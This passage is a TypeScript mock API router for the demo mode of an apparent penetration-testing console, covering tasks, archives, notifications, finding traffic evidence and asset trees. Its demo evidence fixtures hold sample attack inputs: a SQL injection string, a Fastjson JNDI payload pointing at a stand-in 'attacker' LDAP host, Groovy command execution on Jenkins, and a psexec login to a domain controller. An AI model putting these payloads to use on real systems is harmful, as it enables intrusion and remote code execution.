// Mock ルーター: (method, path) を lib/mock/data の静的データへ対応付ける。
// 未一致はすべて安全な既定（[] / {} / {ok:true}）を返し、どのページも落ちないようにする。
// NEXT_PUBLIC_MOCK=1 のときだけ、api.ts の http() からここに短絡する。

import {
  classifyCompanyScopeLine,
  companyScopeErrorText,
  companyScopeRuleError,
  isCompanyScopeKind,
  normalizeCompanyScopeValue,
} from "../company-scope";
import type {
  Activity,
  ArchiveBatchItem,
  Asset,
  AssetInterceptRule,
  BatchControlItem,
  Company,
  CompanyScopeRule,
  Conversation,
  EvidenceBodyPreview,
  FindingRetest,
  FindingTraffic,
  FindingTrafficBinding,
  GameActionID,
  GameCatalogResponse,
  GameHistoryItem,
  GameInterruptResult,
  GameProgress,
  GameRunState,
  ICEDecoySpec,
  ICEEvent,
  ICEEvidenceRecord,
  ICELiminalStats,
  ICELockdownInfo,
  ICERevokedSession,
  ICEStatus,
  IntentAsset,
  NotificationChannel,
  NotificationDelivery,
  NotificationFilter,
  ScopeRow,
  Task,
  TaskArchive,
  TaskAssetMutation,
  TaskAssetScopeMutation,
  TaskCategory,
  TaskLLMResolution,
  TaskScopeRow,
  TaskTemplate,
  TrafficEvidenceRole,
  TrafficEvidenceSnapshot,
} from "../types";
import * as D from "./data";
import { allowCandidateRule, allowRuleEnableRefusal, hostNeedsOwnership, isIPAddress } from "./ownership";

const delay = (ms = 120) => new Promise((r) => setTimeout(r, ms));

// Requests mutate a runtime copy, never the exported fixtures. This keeps module
// initialization deterministic for tests/HMR while preserving state across mock calls.
const mockInterceptHistory = structuredClone(D.interceptHistory);
const mockInterceptPending = structuredClone(D.interceptPending);
const mockInterceptDetails = structuredClone(D.interceptDetails);
const mockTasks = structuredClone(D.tasks);
const mockFindings = structuredClone(D.findings);
const mockLLMRecords = structuredClone(D.llmRecords);
const mockTaskTemplates = structuredClone(D.taskTemplates);
const mockTaskCategories = structuredClone(D.taskCategories);
const mockConversations = structuredClone(D.conversations);
const mockRetests: FindingRetest[] = [];
const mockRetestMessages: Record<number, Activity[]> = {};
const mockContainment = structuredClone(D.taskContainment);
const mockJudgmentRuns = structuredClone(D.judgmentRuns);
const mockJudgmentRequests = new Map<string, (typeof mockJudgmentRuns)[string]>();

const MOCK_NOTIFY_KINDS = [
  { kind: "dingtalk", default_rate_per_min: 20, secret_keys: ["webhook", "secret"] },
  { kind: "email", default_rate_per_min: 60, secret_keys: ["password"] },
  { kind: "feishu", default_rate_per_min: 100, secret_keys: ["webhook", "secret"] },
  { kind: "telegram", default_rate_per_min: 20, secret_keys: ["bot_token"] },
  { kind: "webhook", default_rate_per_min: 0, secret_keys: ["url", "headers"] },
  { kind: "wecom", default_rate_per_min: 20, secret_keys: ["webhook"] },
];

// デモ用の通知チャンネルと送信記録。隔離・冷却の通知と脆弱性の通知の見分けと、
// チャンネルごとの隔離・冷却のミュート設定（filter.mute_containment）を画面で確かめられるようにする。
const mockNotifyChannels: NotificationChannel[] = [
  {
    id: 1,
    name: "緊急対応ルーム",
    kind: "dingtalk",
    enabled: true,
    mode: "realtime",
    config: { webhook: "__masked__:…demo1" },
    filter: { min_severity: "high", on_status_change: true, mute_containment: false },
    rate_per_min: 20,
    created_at: "2026-11-28T09:00:00Z",
    updated_at: "2026-12-01T00:00:00Z",
    secret_keys: ["webhook", "secret"],
  },
  {
    id: 2,
    name: "脆弱性記録 Webhook",
    kind: "webhook",
    enabled: true,
    mode: "digest",
    config: { url: "__masked__:…hook", method: "POST" },
    filter: { min_severity: "medium", mute_containment: true },
    rate_per_min: 0,
    created_at: "2026-11-29T09:00:00Z",
    updated_at: "2026-12-01T00:00:00Z",
    secret_keys: ["url", "headers"],
  },
];
let nextMockNotifyChannelId = 3;

const mockNotifyDeliveries: NotificationDelivery[] = [
  {
    id: 104,
    finding_id: "0",
    event_kind: "task_quarantined",
    channel_id: 1,
    channel_name: "緊急対応ルーム",
    channel_kind: "dingtalk",
    state: "sent",
    attempts: 1,
    last_error: "",
    created_at: "2026-12-01T02:15:00Z",
    sent_at: "2026-12-01T02:15:01Z",
    next_attempt_at: "2026-12-01T02:15:00Z",
    title: "メールゲートウェイ境界診断",
    severity: "",
  },
  {
    id: 103,
    finding_id: "0",
    event_kind: "task_cooldown",
    channel_id: 1,
    channel_name: "緊急対応ルーム",
    channel_kind: "dingtalk",
    state: "sent",
    attempts: 1,
    last_error: "",
    created_at: "2026-12-01T02:10:00Z",
    sent_at: "2026-12-01T02:10:01Z",
    next_attempt_at: "2026-12-01T02:10:00Z",
    title: "決済 API 権限検査",
    severity: "",
  },
  {
    id: 102,
    finding_id: "101",
    event_kind: "finding_created",
    channel_id: 1,
    channel_name: "緊急対応ルーム",
    channel_kind: "dingtalk",
    state: "sent",
    attempts: 1,
    last_error: "",
    created_at: "2026-12-01T01:40:00Z",
    sent_at: "2026-12-01T01:40:02Z",
    next_attempt_at: "2026-12-01T01:40:00Z",
    title: "管理 API における認可バイパス",
    severity: "high",
  },
  {
    id: 101,
    finding_id: "102",
    event_kind: "finding_status_changed",
    channel_id: 2,
    channel_name: "脆弱性記録 Webhook",
    channel_kind: "webhook",
    state: "failed",
    attempts: 3,
    last_error: "接続先が応答しませんでした（デモデータ）",
    created_at: "2026-12-01T01:20:00Z",
    next_attempt_at: "2026-12-01T01:21:00Z",
    title: "設定エンドポイントからの情報露出",
    severity: "medium",
  },
];

// ── 関連トラフィック証跡 (finding traffic) ─────────────────────────────────────
// バックエンドはリクエスト／レスポンスのスナップショットを evidence テーブルに分けて保存し、フロントの詳細ページは FindingTrafficPanel で表示する。
// demo では一部の脆弱性にあらかじめバインディングを置き、スナップショットは mock のキャプチャ (data.traffic.exchanges) を直接参照する。
// 残りの脆弱性は空のバインディングを返す。このルートがないと、詳細ページは空オブジェクトを読んで bindings.length に触れ、ページ全体が落ちる。
const mockExchangeById = new Map((D.traffic.exchanges ?? []).map((exchange) => [exchange.id, exchange]));

interface MockBindingSeed {
  traffic_id: string;
  role: TrafficEvidenceRole;
  note?: string;
}

// 脆弱性ごとにあらかじめ置くトラフィック証跡 (finding id → バインドしたキャプチャ)。脆弱性の意味に合うリクエストを選び、
// demo 詳細ページの「関連トラフィック」が実在するように見せる。
const mockFindingTrafficSeeds: Record<string, MockBindingSeed[]> = {
  "f-1": [
    {
      traffic_id: "x-2",
      role: "proof",
      note: "q パラメーターのインジェクション payload により、応答に MSSQL のエラーがエコーされました。",
    },
  ],
  "f-2": [
    { traffic_id: "x-8", role: "baseline", note: "自分の注文 id=1001 を、正常時の対照として使いました。" },
    { traffic_id: "x-9", role: "proof", note: "id=1002 に変えて権限を回避し、他人の注文を読み取りました。" },
  ],
  "f-12": [
    { traffic_id: "x-15", role: "proof", note: "Fastjson の @type JNDI payload で、逆方向の接続を引き起こしました。" },
    {
      traffic_id: "x-16",
      role: "verification",
      note: "2 回目のリクエストで、コマンド実行が成立したことを確認しました。",
    },
  ],
  "f-15": [
    { traffic_id: "x-17", role: "baseline", note: "Jenkins Script Console に未認証でアクセスできます。" },
    { traffic_id: "x-18", role: "proof", note: "scriptText で Groovy コマンドを実行し、SYSTEM が返されました。" },
  ],
  "f-17": [
    {
      traffic_id: "x-19",
      role: "proof",
      note: "psexec で svc_deploy アカウントを使い、ドメインコントローラー DC01 にログインしました。",
    },
  ],
};

// demo は固定の電文本文を使い、詳細ページの Request/Response が空にならないようにする。
const mockEvidenceBodies: Record<string, { req: string; resp: string }> = {
  "x-2": {
    req: "q=1' AND 1=CONVERT(int,@@version)--",
    resp: '{"error":"Conversion failed when converting the nvarchar value \'Microsoft SQL Server 2019 ...\' to data type int."}',
  },
  "x-8": { req: "", resp: '{"order_id":1001,"user_id":42,"amount":199.00}' },
  "x-9": {
    req: "",
    resp: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"ソウル市江南区 ****","phone":"138****6021"}',
  },
  "x-15": {
    req: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}',
    resp: '{"status":"error","message":"internal server error"}',
  },
  "x-16": { req: '{"cmd":"id"}', resp: '{"status":"ok","out":"uid=33(www-data) gid=33(www-data)"}' },
  "x-17": { req: "", resp: "<html><title>Jenkins Script Console</title>..." },
  "x-18": { req: "script=println 'whoami'.execute().text", resp: "nt authority\\system" },
  "x-19": { req: "[psexec] acme/svc_deploy@10.10.10.10", resp: "[*] Got SYSTEM on DC01" },
};

// 実行時の状態: finding id → バインディング一覧 (追加・削除・並べ替え可、demo のメモリ状態)。初回アクセスでシードから初期化する。
const mockFindingTraffic: Record<string, FindingTrafficBinding[]> = {};
const mockFindingTrafficVersion: Record<string, number> = {};
let mockBindingSeq = 900;

function mockBuildSnapshot(trafficId: string): TrafficEvidenceSnapshot {
  const exchange = mockExchangeById.get(trafficId);
  const capturedAt = exchange ? Math.floor(Date.parse(exchange.ts) / 1000) : 0;
  let pathAndQuery = "/";
  try {
    if (exchange) pathAndQuery = new URL(exchange.url).pathname + new URL(exchange.url).search;
  } catch {
    // 取れないときはルートパスに戻す。
  }
  const body = mockEvidenceBodies[trafficId];
  return {
    id: `snap-${trafficId}`,
    source_traffic_id: trafficId,
    captured_at: capturedAt,
    url: exchange?.url ?? "",
    method: exchange?.method ?? "GET",
    status: exchange?.status ?? 0,
    content_type: exchange?.content_type ?? "",
    req_head: `${exchange?.method ?? "GET"} ${pathAndQuery} HTTP/1.1\nHost: ${exchange?.host ?? ""}`,
    resp_head: `HTTP/1.1 ${exchange?.status ?? 0}\nContent-Type: ${exchange?.content_type ?? ""}`,
    req_hash: `req-${trafficId}`,
    resp_hash: `resp-${trafficId}`,
    req_len: body ? new TextEncoder().encode(body.req).length : 0,
    resp_len: exchange?.resp_len ?? (body ? new TextEncoder().encode(body.resp).length : 0),
  };
}

function mockTrafficBindings(findingID: string): FindingTrafficBinding[] {
  if (!mockFindingTraffic[findingID]) {
    const seeds = mockFindingTrafficSeeds[findingID] ?? [];
    mockFindingTraffic[findingID] = seeds.map((seed, index) => ({
      id: String(++mockBindingSeq),
      finding_id: findingID,
      snapshot_id: `snap-${seed.traffic_id}`,
      role: seed.role,
      note: seed.note ?? "",
      position: index,
      created_at: new Date(Date.now() - (seeds.length - index) * 1000).toISOString(),
      snapshot: mockBuildSnapshot(seed.traffic_id),
    }));
    mockFindingTrafficVersion[findingID] = 1;
  }
  return mockFindingTraffic[findingID];
}

function mockTrafficSummary(findingID: string): FindingTraffic {
  const bindings = mockTrafficBindings(findingID).map((binding, index) => ({
    ...binding,
    position: index,
    // 一覧／要約 API は電文ヘッダーを外す。バックエンドの trafficSummary と同じ。
    snapshot: { ...binding.snapshot, req_head: "", resp_head: "" },
  }));
  const version = mockFindingTrafficVersion[findingID] ?? 1;
  return { finding_id: findingID, version, report_version: version, bindings };
}

function mockTrafficCount(findingID: string): number {
  return mockTrafficBindings(findingID).length;
}

function mockEvidencePreview(text: string): EvidenceBodyPreview {
  return { content: text, offset: 0, total: text.length, next_offset: text.length, truncated: false, binary: false };
}

function advanceMockRetests() {
  for (const retest of mockRetests) {
    if (retest.status !== "running" || retest.conversation_id == null) continue;
    if (Date.now() - Date.parse(retest.created_at) < 15000) continue;
    retest.status = "completed";
    retest.verdict = "inconclusive";
    retest.summary = "デモ環境では実際の検証を行わないため、脆弱性の現在の状態を確認できません。";
    retest.evidence =
      "### デモ記録\n\n元の脆弱性に関連付けました。この環境は実際の Agent に接続されておらず、対象にもリクエストを送らないため、実際のデプロイ環境で再検証を行ってください。";
    retest.finished_at = new Date().toISOString();
    mockRetestMessages[retest.conversation_id].push({
      seq: 3,
      worker: "retester",
      ts: retest.finished_at,
      kind: "text",
      summary: retest.summary,
      detail: retest.evidence,
    });
  }
}

function stopMockRetest(conversationID: number) {
  for (const retest of mockRetests) {
    if (retest.conversation_id !== conversationID || !["pending", "running"].includes(retest.status)) continue;
    retest.status = "stopped";
    retest.finished_at = new Date().toISOString();
    retest.error = "デモ再検証を停止しました";
  }
}
const mockIntents = structuredClone(D.intents);
const mockCompanies = structuredClone(D.companies);
const mockAssets = structuredClone(D.assets);
const mockActivity = structuredClone(D.activity);
type MockTaskArchiveSnapshot = {
  task: Task;
  numericTaskID: number;
  assetIDs: number[];
  assetSources: Array<[number, MockTaskAssetSource]>;
};
type MockTaskArchive = TaskArchive & { snapshot: MockTaskArchiveSnapshot };
const mockTaskArchives: MockTaskArchive[] = [];
let nextMockTaskArchiveID = 1;
const mockTaskAssetIDs = new Map(D.tasks.map((task, index) => [task.id, index + 1]));
const mockTaskScopes = new Map<string, TaskScopeRow[]>();
type MockTaskAssetSource = Pick<Asset, "task_source" | "task_source_summary" | "task_source_node_id">;
const mockTaskAssetSources = new Map<string, MockTaskAssetSource>();
let nextMockTaskAssetID = D.tasks.length + 1;
let mockActiveTask = D.ACTIVE_TASK;

function mockTaskAssetSourceKey(taskID: string, assetID: number): string {
  return JSON.stringify([taskID, assetID]);
}

function publicMockTaskArchive(archive: MockTaskArchive): TaskArchive {
  const { snapshot: _snapshot, ...item } = archive;
  return structuredClone(item);
}

function mockArchiveTaskID(taskID: string): number {
  const numeric = Number(taskID);
  if (Number.isSafeInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetID(taskID) ?? 0;
}

function mockTaskArchiveBlocker(taskID: string): string | undefined {
  return mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  )?.id;
}

function publicMockTask(task: Task): Task {
  const item = structuredClone(task);
  const blocker = mockTaskArchiveBlocker(task.id);
  if (blocker) item.archive_blocked_by_task_id = blocker;
  else delete item.archive_blocked_by_task_id;
  return item;
}

function mockArchiveTask(taskID: string): MockTaskArchive {
  const task = mockTasks.find((item) => item.id === taskID);
  if (!task) throw new Error("タスクが見つかりません");
  if (!["paused", "done", "failed", "timeout"].includes(task.status) && !task.paused) {
    throw new Error(
      task.queued
        ? "待機列にあるタスクは、先に一時停止する必要があります"
        : "実行中のタスクは、先に一時停止する必要があります",
    );
  }
  const existing = mockTaskArchives.find((item) => item.task_id === mockArchiveTaskID(taskID));
  if (existing) throw new Error("タスクはすでにアーカイブ待ちの列にあります");
  const dependent = mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  );
  if (dependent)
    throw new Error(
      `まだアーカイブされていないタスク #${dependent.id} がこのタスクを直接引き継いでいるため、いまはアーカイブできません`,
    );

  const numericTaskID = mockArchiveTaskID(taskID);
  const assetIDs = mockAssets.filter((asset) => asset.task_ids.includes(numericTaskID)).map((asset) => asset.id);
  const assetSources: Array<[number, MockTaskAssetSource]> = [];
  for (const assetID of assetIDs) {
    const source = mockTaskAssetSources.get(mockTaskAssetSourceKey(taskID, assetID));
    if (source) assetSources.push([assetID, structuredClone(source)]);
  }
  const findings = mockFindings.filter((finding) => finding.task_id === taskID);
  const llmRecords = mockLLMRecords.filter((record) => record.task_id === taskID);
  const tokens = task.tokens ?? { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 };
  const now = new Date().toISOString();
  const archive: MockTaskArchive = {
    id: nextMockTaskArchiveID++,
    task_id: numericTaskID,
    state: "archive_queued",
    phase: "アーカイブ待ち",
    progress: 0,
    format_version: 1,
    original_size: 0,
    compressed_size: 0,
    task_name: task.name ?? "",
    task_description: task.description,
    task_goal: task.goal,
    original_status: task.status,
    category_id: task.category_id,
    category_name: task.category_name,
    source_task_ids: (task.source_task_ids ?? []).map(mockArchiveTaskID).filter((id) => id > 0),
    remaining_timeout_seconds: 0,
    data_counts: {
      assets: assetIDs.length,
      findings: findings.length,
      llm_records: llmRecords.length,
    },
    aggregate_stats: {
      tokens: {
        calls: llmRecords.length,
        input_tokens: tokens.input_tokens,
        output_tokens: tokens.output_tokens,
        cache_read_tokens: tokens.cache_read_tokens,
        cache_write_tokens: tokens.cache_write_tokens,
      },
      findings: findings.reduce<Record<string, number>>((counts, finding) => {
        counts[finding.severity] = (counts[finding.severity] ?? 0) + 1;
        return counts;
      }, {}),
    },
    requested_at: now,
    created_at: now,
    updated_at: now,
    snapshot: { task: structuredClone(task), numericTaskID, assetIDs, assetSources },
  };
  mockTaskArchives.unshift(archive);
  setTimeout(() => {
    if (archive.state !== "archive_queued") return;
    archive.state = "archiving";
    archive.phase = "タスクデータを圧縮中";
    archive.progress = 55;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "archiving" && archive.state !== "archive_queued") return;
    archive.state = "ready";
    archive.phase = "アーカイブ完了";
    archive.progress = 100;
    archive.archived_at = new Date().toISOString();
    archive.updated_at = archive.archived_at;
    archive.original_size = Math.max(4096, JSON.stringify(archive.snapshot).length * 4);
    archive.compressed_size = Math.max(1024, Math.round(archive.original_size * 0.32));
    const index = mockTasks.findIndex((item) => item.id === taskID);
    if (index >= 0) mockTasks.splice(index, 1);
    for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((id) => id !== numericTaskID);
    deleteMockTaskAssetSources(taskID);
    if (mockActiveTask === taskID) {
      mockActiveTask = mockTasks[0]?.id ?? "";
      for (const item of mockTasks) item.active = item.id === mockActiveTask;
    }
  }, 500);
  return archive;
}

function mockRestoreArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "restore_failed")
    throw new Error("現在のアーカイブ状態では復元できません");
  archive.state = "restore_queued";
  archive.phase = "復元待ち";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "restore_queued") return;
    archive.state = "restoring";
    archive.phase = "タスクデータを復元中";
    archive.progress = 60;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "restoring" && archive.state !== "restore_queued") return;
    const restored = structuredClone(archive.snapshot.task);
    restored.active = false;
    restored.queued = false;
    if (!mockTasks.some((task) => task.id === restored.id)) mockTasks.push(restored);
    mockTaskAssetIDs.set(restored.id, archive.snapshot.numericTaskID);
    for (const assetID of archive.snapshot.assetIDs) {
      const asset = mockAssets.find((candidate) => candidate.id === assetID);
      if (asset && !asset.task_ids.includes(archive.snapshot.numericTaskID)) {
        asset.task_ids.push(archive.snapshot.numericTaskID);
      }
    }
    for (const [assetID, source] of archive.snapshot.assetSources) setMockTaskAssetSource(restored.id, assetID, source);
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
    sortMockTasks();
  }, 500);
}

function mockDeleteArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "delete_failed")
    throw new Error("現在のアーカイブ状態では完全に削除できません");
  const dependent = mockTaskArchives.find(
    (candidate) => candidate.id !== archive.id && candidate.source_task_ids.includes(archive.task_id),
  );
  if (dependent)
    throw new Error(`このアーカイブは、まだタスク #${dependent.task_id} が依存しているため、完全に削除できません`);
  archive.state = "delete_queued";
  archive.phase = "完全削除待ち";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "delete_queued") return;
    archive.state = "deleting";
    archive.phase = "アーカイブパッケージを削除中";
    archive.progress = 70;
  }, 100);
  setTimeout(() => {
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
  }, 450);
}

function setMockTaskAssetSource(taskID: string, assetID: number, source: MockTaskAssetSource) {
  mockTaskAssetSources.set(mockTaskAssetSourceKey(taskID, assetID), source);
}

function mockAssetForTask(taskID: string, asset: Asset): Asset {
  const source = mockTaskAssetSources.get(mockTaskAssetSourceKey(taskID, asset.id));
  return source ? { ...asset, ...source } : asset;
}

function deleteMockTaskAssetSources(taskID: string, assetID?: number) {
  if (assetID !== undefined) {
    mockTaskAssetSources.delete(mockTaskAssetSourceKey(taskID, assetID));
    return;
  }
  for (const key of mockTaskAssetSources.keys()) {
    const [linkedTaskID] = JSON.parse(key) as [string, number];
    if (linkedTaskID === taskID) mockTaskAssetSources.delete(key);
  }
}

function mockTaskAssetID(taskID: string): number | undefined {
  const numeric = Number(taskID);
  if (Number.isInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetIDs.get(taskID);
}

function mockAssetCounts(taskID?: string | null): Record<string, number> {
  const numericTaskID = taskID ? mockTaskAssetID(taskID) : undefined;
  return mockAssets.reduce<Record<string, number>>((counts, asset) => {
    if (taskID && (numericTaskID === undefined || !asset.task_ids.includes(numericTaskID))) return counts;
    counts[asset.type] = (counts[asset.type] ?? 0) + 1;
    return counts;
  }, {});
}

function mockAssetMatchesDSL(asset: Asset, dsl: string): boolean {
  const query = dsl
    .replaceAll(/[()"]/g, " ")
    .replaceAll(/\b(?:AND|OR)\b/gi, " ")
    .replaceAll(/\b[a-z_][a-z0-9_]*(?:==|!=|>=|<=|=|>|<)/gi, " ")
    .trim()
    .toLowerCase();
  if (!query) return true;
  const haystack = JSON.stringify(asset).toLowerCase();
  return query.split(/\s+/).every((term) => haystack.includes(term));
}

// mockFilterFindings は発見ページの共通フィルター (深刻度／状態／種類／タスク／キーワード) を適用する。資産
// サブツリーの絞り込みは別途 mockApplyAssetScope に任せる。バックエンド FindingFilter.where() の分担と同じ。
function mockFilterFindings(q: URLSearchParams): (typeof mockFindings)[number][] {
  let list = mockFindings.filter((finding) => mockFindingMatchesQuery(finding, q.get("q")));
  const severity = q.get("severity");
  const status = q.get("status");
  const vulnclass = q.get("vulnclass");
  const taskID = q.get("task_id");
  if (severity) list = list.filter((finding) => finding.severity === severity);
  if (status) list = list.filter((finding) => finding.status === status);
  if (vulnclass) list = list.filter((finding) => finding.vulnclass === vulnclass);
  if (taskID === "__unassigned__") list = list.filter((finding) => !finding.task_id);
  else if (taskID) list = list.filter((finding) => finding.task_id === taskID);
  return list;
}

function mockFindingMatchesQuery(finding: (typeof mockFindings)[number], query: string | null): boolean {
  const needle = query?.trim().toLowerCase();
  if (!needle) return true;
  return [finding.name, finding.vulnclass, finding.summary, finding.evidence, finding.report].some((value) =>
    String(value ?? "")
      .toLowerCase()
      .includes(needle),
  );
}

// ── 「資産別」ビュー ──────────────────────────────────────────────────────────
// バックエンドは木を db/finding_assets.go で組む (発見のある資産だけを集め、祖先を層ごとに補い、件数は
// 祖先チェーンで重複を除いて足す)。ここでは同じ親子の優先順位をメモリ上で再現し、demo の階層、
// 件数、サブツリー絞り込みを本物のバックエンドと揃える。

const UNASSIGNED_ASSET = "__none__";

function mockAssetLabel(asset: (typeof mockAssets)[number]): string {
  // URL のないサービスにはポートを補う。補わないとラベルがホストの IP／ドメインの行とまったく同じになる (バックエンドと同じ)。
  if (asset.type === "service" && !asset.url) {
    const host = asset.domain || asset.ip;
    if (host && asset.port) return `${host}:${asset.port}`;
  }
  return asset.url || asset.domain || asset.ip || asset.app_name || `#${asset.id}`;
}

// mockAssetHost はバックエンドの hostPortOf と同じ: まず domain、次に URL の host、最後に ip。
function mockAssetHost(asset: (typeof mockAssets)[number]): { host: string; port: number } {
  let host = asset.domain ?? "";
  let port = asset.port ?? 0;
  if (!host && asset.url) {
    try {
      const url = new URL(asset.url);
      host = url.hostname.replace(/^\[|\]$/g, "");
      if (!port) port = Number(url.port) || (url.protocol === "https:" ? 443 : 80);
    } catch {
      // 不正な URL なら ip に戻す。
    }
  }
  if (!host) host = asset.ip ?? "";
  return { host, port };
}

interface MockAssetTreeNode {
  key: string;
  parent?: string;
  kind: string;
  label: string;
  asset_id?: number;
  company_id?: number;
  self: number;
  total: number;
  critical: number;
  high: number;
  medium: number;
  low: number;
  last_found_at: string;
}

// mockBuildAssetTree は、ほかの条件で絞り込んだ発見の集合から資産の木を組む。
function mockBuildAssetTree(list: (typeof mockFindings)[number][]): MockAssetTreeNode[] {
  const hit = new Set<number>();
  for (const finding of list) {
    for (const ref of finding.assets ?? []) hit.add(Number(ref.id));
  }

  // 当たった資産を集め、祖先 (ホストの service / サブドメイン / IP / ルートドメイン) を層ごとに補う。
  const picked = new Map<number, (typeof mockAssets)[number]>();
  for (const asset of mockAssets) if (hit.has(asset.id)) picked.set(asset.id, asset);
  for (let round = 0; round < 4; round++) {
    const before = picked.size;
    for (const asset of [...picked.values()]) {
      const { host } = mockAssetHost(asset);
      const wanted = mockAssets.filter((candidate) => {
        if (picked.has(candidate.id)) return false;
        if (asset.type === "endpoint" && candidate.type === "service") {
          return mockAssetHost(candidate).host === host;
        }
        if (asset.type === "service" || asset.type === "endpoint") {
          return (
            (candidate.type === "subdomain" && candidate.domain === host) ||
            (candidate.type === "ip" && candidate.ip === host)
          );
        }
        if (asset.type === "subdomain") {
          return candidate.type === "root_domain" && candidate.domain === asset.root_domain;
        }
        return false;
      });
      for (const candidate of wanted) picked.set(candidate.id, candidate);
    }
    if (picked.size === before) break;
  }

  const nodes = new Map<string, MockAssetTreeNode>();
  const parentOf = new Map<string, string>();
  const key = (id: number) => `a:${id}`;
  for (const asset of picked.values()) {
    nodes.set(key(asset.id), {
      key: key(asset.id),
      kind: asset.type,
      label: mockAssetLabel(asset),
      asset_id: asset.id,
      company_id: asset.company_id,
      self: 0,
      total: 0,
      critical: 0,
      high: 0,
      medium: 0,
      low: 0,
      last_found_at: "",
    });
  }

  // 親子関係: db/finding_assets.go の firstOf の優先順位と同じ。
  const find = (predicate: (a: (typeof mockAssets)[number]) => boolean) => {
    const asset = [...picked.values()].find(predicate);
    return asset ? key(asset.id) : "";
  };
  for (const asset of picked.values()) {
    const { host, port } = mockAssetHost(asset);
    let parent = "";
    if (asset.type === "subdomain") {
      parent = find((a) => a.type === "root_domain" && a.domain === asset.root_domain);
    } else if (asset.type === "service") {
      parent =
        find((a) => a.type === "subdomain" && (a.domain === asset.domain || a.domain === host)) ||
        find((a) => a.type === "ip" && (a.ip === asset.ip || a.ip === host)) ||
        find((a) => a.type === "root_domain" && a.domain === asset.root_domain);
    } else if (asset.type === "endpoint") {
      parent =
        find((a) => {
          if (a.type !== "service") return false;
          const svc = mockAssetHost(a);
          return svc.host === host && svc.port === port;
        }) ||
        find((a) => a.type === "service" && mockAssetHost(a).host === host) ||
        find((a) => a.type === "subdomain" && (a.domain === host || a.domain === asset.domain)) ||
        find((a) => a.type === "ip" && (a.ip === host || a.ip === asset.ip)) ||
        find((a) => a.type === "root_domain" && a.domain === asset.root_domain);
    }
    if (parent && parent !== key(asset.id)) {
      parentOf.set(key(asset.id), parent);
      const node = nodes.get(key(asset.id));
      if (node) node.parent = parent;
    }
  }

  // 企業層: 所属が確かにある最上位の資産 (ルートドメイン / IP / アプリ) にだけ補う。所属がなければ、その資産自身が最上位になる。
  for (const node of [...nodes.values()]) {
    if (node.parent || !node.company_id) continue;
    if (!["root_domain", "ip", "app"].includes(node.kind)) continue;
    const company = mockCompanies.find((candidate) => candidate.id === node.company_id);
    if (!company) continue;
    const companyKey = `c:${company.id}`;
    if (!nodes.has(companyKey)) {
      nodes.set(companyKey, {
        key: companyKey,
        kind: "company",
        label: company.name,
        company_id: company.id,
        self: 0,
        total: 0,
        critical: 0,
        high: 0,
        medium: 0,
        low: 0,
        last_found_at: "",
      });
    }
    node.parent = companyKey;
    parentOf.set(node.key, companyKey);
  }

  // 件数: 1 件の発見について、各資産の祖先チェーンを上へたどり、重複を除いた key の集合を集めてから 1 ずつ足す。
  const unassigned: MockAssetTreeNode = {
    key: UNASSIGNED_ASSET,
    kind: "none",
    label: "未関連付けの資産",
    self: 0,
    total: 0,
    critical: 0,
    high: 0,
    medium: 0,
    low: 0,
    last_found_at: "",
  };
  const bump = (node: MockAssetTreeNode, finding: (typeof mockFindings)[number]) => {
    node.total++;
    if (finding.severity === "critical") node.critical++;
    else if (finding.severity === "high") node.high++;
    else if (finding.severity === "medium") node.medium++;
    else if (finding.severity === "low") node.low++;
    if (finding.ts > node.last_found_at) node.last_found_at = finding.ts;
  };
  for (const finding of list) {
    const direct = (finding.assets ?? []).map((ref) => nodes.get(`a:${ref.id}`)).filter((n) => n !== undefined);
    if (direct.length === 0) {
      bump(unassigned, finding);
      unassigned.self++;
      continue;
    }
    const touched = new Set<string>();
    for (const node of direct) {
      node.self++;
      for (let cur: string | undefined = node.key; cur; cur = parentOf.get(cur)) touched.add(cur);
    }
    for (const k of touched) {
      const node = nodes.get(k);
      if (node) bump(node, finding);
    }
  }

  const out = [...nodes.values()].filter((node) => node.total > 0);
  if (unassigned.total > 0) out.push(unassigned);
  out.sort((left, right) => {
    if ((left.kind === "none") !== (right.kind === "none")) return left.kind === "none" ? 1 : -1;
    return right.total - left.total || left.label.localeCompare(right.label);
  });
  return out;
}

// mockAssetScopeIds は資産木のノード key を、サブツリー全体の資産 id 集合へ広げる。バックエンドの
// applyAssetScope と同じ意味。miss=true はそのノードが現在の絞り込みに存在しない → 結果は常に空。
function mockAssetScopeIds(
  scope: string,
  list: (typeof mockFindings)[number][],
): { ids: Set<string>; none: boolean; miss: boolean } {
  if (scope === UNASSIGNED_ASSET) return { ids: new Set(), none: true, miss: false };
  const nodes = mockBuildAssetTree(list);
  if (!nodes.some((node) => node.key === scope)) return { ids: new Set(), none: false, miss: true };
  const children = new Map<string, MockAssetTreeNode[]>();
  for (const node of nodes) {
    if (!node.parent) continue;
    children.set(node.parent, [...(children.get(node.parent) ?? []), node]);
  }
  const ids = new Set<string>();
  const queue = [scope];
  const seen = new Set(queue);
  while (queue.length > 0) {
    const cur = queue.shift() as string;
    const node = nodes.find((candidate) => candidate.key === cur);
